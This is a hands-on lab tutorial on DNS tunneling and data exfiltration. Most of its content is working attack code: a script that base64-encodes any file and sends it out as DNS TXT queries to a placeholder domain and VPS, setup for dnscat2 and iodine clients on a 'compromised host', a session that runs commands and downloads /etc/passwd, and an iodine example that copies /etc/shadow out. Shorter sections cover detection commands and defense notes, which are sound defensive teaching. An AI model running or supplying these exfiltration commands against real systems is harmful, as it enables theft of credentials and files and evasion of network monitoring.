# DNS Tunneling & Exfiltration — Lab

## Overview

DNS is almost never blocked — firewalls allow outbound UDP 53. DNS tunneling hides data inside DNS queries and responses. Against your **own DNS server or VPS**.

---

## 1. How DNS Tunneling Works

```
Data → Encode → subdomain queries → DNS server → Decode → Data
                                    ↓
                              Your controlled DNS
```

Each DNS query looks like: `data1234.your-domain.com`

To an observer, it's just DNS lookups. To you, the subdomain contains exfiltrated data.

---

## 2. Simple Data Exfiltration via DNS

### Manual — using `host` command

```bash
# Basic exfiltration — one character per query
for char in $(echo -n "secret_data" | xxd -p | fold -w2); do
    host "$char.your-domain.com"
    sleep 0.1
done
```

### On your server — capture queries

```bash
# On your DNS server (VPS), listen for the queries
sudo tcpdump -ni any port 53 | grep "your-domain.com"
```

### Full file exfiltration

```bash
#!/bin/bash
# exfil_dns.sh — Exfiltrate a file via DNS queries

FILE=$1
DOMAIN="your-domain.com"  # Replace with your domain
DNS_SERVER="YOUR_VPS_IP"

if [ -z "$FILE" ]; then
    echo "Usage: $0 /path/to/file"
    exit 1
fi

echo "[*] Exfiltrating $FILE via DNS..."

# Base64 encode, chunk, and send
base64 "$FILE" | fold -w 32 | while read chunk; do
    # DNS TXT query — the server can log this
    nslookup -type=TXT "$chunk.$DOMAIN" $DNS_SERVER 2>/dev/null
    sleep 0.05
done

# Signal end of file
nslookup -type=TXT "EOF.$DOMAIN" $DNS_SERVER 2>/dev/null
echo "[+] Exfiltration complete"
```

### On your VPS — collect data

```bash
# Capture the exfiltrated chunks
sudo tcpdump -ni any port 53 -w dns_exfil.pcap

# Extract and decode (after capture)
tshark -r dns_exfil.pcap -Y "dns.qry.type == 16" -T fields -e dns.qry.name | \
  grep "\.$DOMAIN" | sed "s/\.$DOMAIN//" | head -n -1 > /tmp/received_chunks.txt

# Reassemble
cat /tmp/received_chunks.txt | tr -d '\n' | base64 -d > recovered_file
```

---

## 3. DNS Tunneling with dnscat2

### Server (your VPS)

```bash
git clone https://github.com/iagox86/dnscat2.git
cd dnscat2/server
sudo gem install bundler
bundle install
ruby dnscat2.rb your-domain.com --dns domain=your-domain.com,host=0.0.0.0,port=53
```

### Client (on compromised host)

```bash
# Windows
dnscat2-v0.07-client-win32.exe --dns server=YOUR_VPS_IP

# Linux
git clone https://github.com/iagox86/dnscat2.git
cd dnscat2/client
make
./dnscat2 --dns server=YOUR_VPS_IP
```

### Interact with sessions

```
dnscat2> window -i 1
Session 1:
  > exec whoami
  > download /etc/passwd
  > upload /local/file.ext
  > shell
```

---

## 4. DNS Tunneling with Iodine

### Server

```bash
sudo apt install -y iodine
sudo iodined -f -c -P secretpassword 10.0.0.1 your-domain.com
```

### Client

```bash
sudo iodine -f -P secretpassword YOUR_VPS_IP your-domain.com

# Now the client gets a virtual IP 10.0.0.2
# Full IP traffic through DNS:
ssh 10.0.0.2
scp /etc/shadow 10.0.0.2:/tmp/
```

---

## 5. DNS Exfiltration Detection

### On your own network — detect the tunnel

```bash
# Check for unusually long DNS queries
sudo tcpdump -ni any port 53 | grep -E '\.{2,}' | head

# Count DNS queries per domain
sudo tcpdump -ni any port 53 -n | grep -oP 'A\?\s+\K[^\s]+' | sort | uniq -c | sort -rn | head -10

# Check for high frequency of TXT queries
sudo tcpdump -ni any port 53 | grep "TXT" | wc -l

# Large number of queries to a single domain
sudo tcpdump -ni any port 53 -n | grep -oP '\K[a-z0-9-]+\.[a-z0-9-]+\.[a-z0-9-]+(?=\. )' | \
  sort | uniq -c | sort -rn | head -10
```

### Detection rules

```bash
# High entropy subdomains (base64-like)
# DNS queries per minute > threshold (50+ queries/minute)
# Domain never seen before (DGA detection)
# Non-standard record types (TXT, NULL, MX instead of A)
# Response size > 512 bytes (EDNS0 large responses)
```

---

## 6. Full Lab Script

```bash
#!/bin/bash
# DNS tunneling lab

DOMAIN=${1:-"example.com"}  # Replace with your domain
VPS=${2:-"1.2.3.4"}         # Replace with your VPS IP

echo "========================================="
echo "DNS Tunneling & Exfiltration Lab"
echo "Domain: $DOMAIN"
echo "VPS: $VPS"
echo "========================================="

# 1. Simple DNS exfiltration demo
echo ""
echo "[1] Simple DNS exfiltration..."
echo "  On VPS:"
echo "    sudo tcpdump -ni any port 53 -w dns.pcap"
echo ""
echo "  On target:"
echo '    for char in $(echo -n "secret" | xxd -p | fold -w2); do'
echo "      host \"\$char.$DOMAIN\" $VPS"
echo "    done"

# 2. Check if dnscat2 is available
echo ""
echo "[2] dnscat2 setup..."
if [ -d "$HOME/dnscat2" ]; then
    echo "  dnscat2 found in $HOME/dnscat2"
else
    echo "  Install: git clone https://github.com/iagox86/dnscat2.git"
fi

# 3. Check iodine
echo ""
echo "[3] iodine setup..."
if command -v iodined &>/dev/null; then
    echo "  iodine installed"
    echo "  Server: sudo iodined -f -c -P pass 10.0.0.1 $DOMAIN"
    echo "  Client: sudo iodine -f -P pass $VPS $DOMAIN"
else
    echo "  Install: sudo apt install -y iodine"
fi

# 4. Detection demo
echo ""
echo "[4] Detection rules:"
echo "  High-frequency DNS queries to single domain"
echo "  Long subdomain labels (>30 chars)"
echo "  High entropy subdomains"
echo "  Non-standard record types (TXT, NULL)"

echo ""
echo "[+] Lab complete."
```

---

## DNS Tunneling vs Detection

| Technique | How it works | Detection |
|---|---|---|
| `host` / `nslookup` | Query per chunk | Count queries, long labels |
| `dnscat2` | Encrypted tunnel over DNS | Traffic analysis, entropy |
| `iodine` | Full IP tunnel over DNS | Rate analysis, TXT queries |
| DNS over HTTPS (DoH) | Tunnel in HTTPS to hide | Harder (looks like web traffic) |

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `dnscat2` | Encrypted C2 tunnel over DNS |
| `iodine` | Full IP tunnel over DNS |
| `tcpdump` / `tshark` | Capture and analyze DNS traffic |
| `nslookup` / `dig` / `host` | Simple DNS queries for testing |
| `dnschef` | Rogue DNS server for MITM |

---

## Defense Notes

- **DNS tunneling** is detectable by query rate, label length, entropy, and record type
- **Block outbound DNS** from non-DNS servers (workstations shouldn't resolve via arbitrary servers)
- **Use DNS over HTTPS** with a trusted resolver — harder to tunnel through
- **Monitor DNS query volume** per client — baseline 100s/day, tunneling is 1000s/day
- **DNS sinkhole** known tunneling domains
- After this lab: run `tcpdump -ni any port 53` on your network for an hour and see what normal DNS looks like vs a tunnel
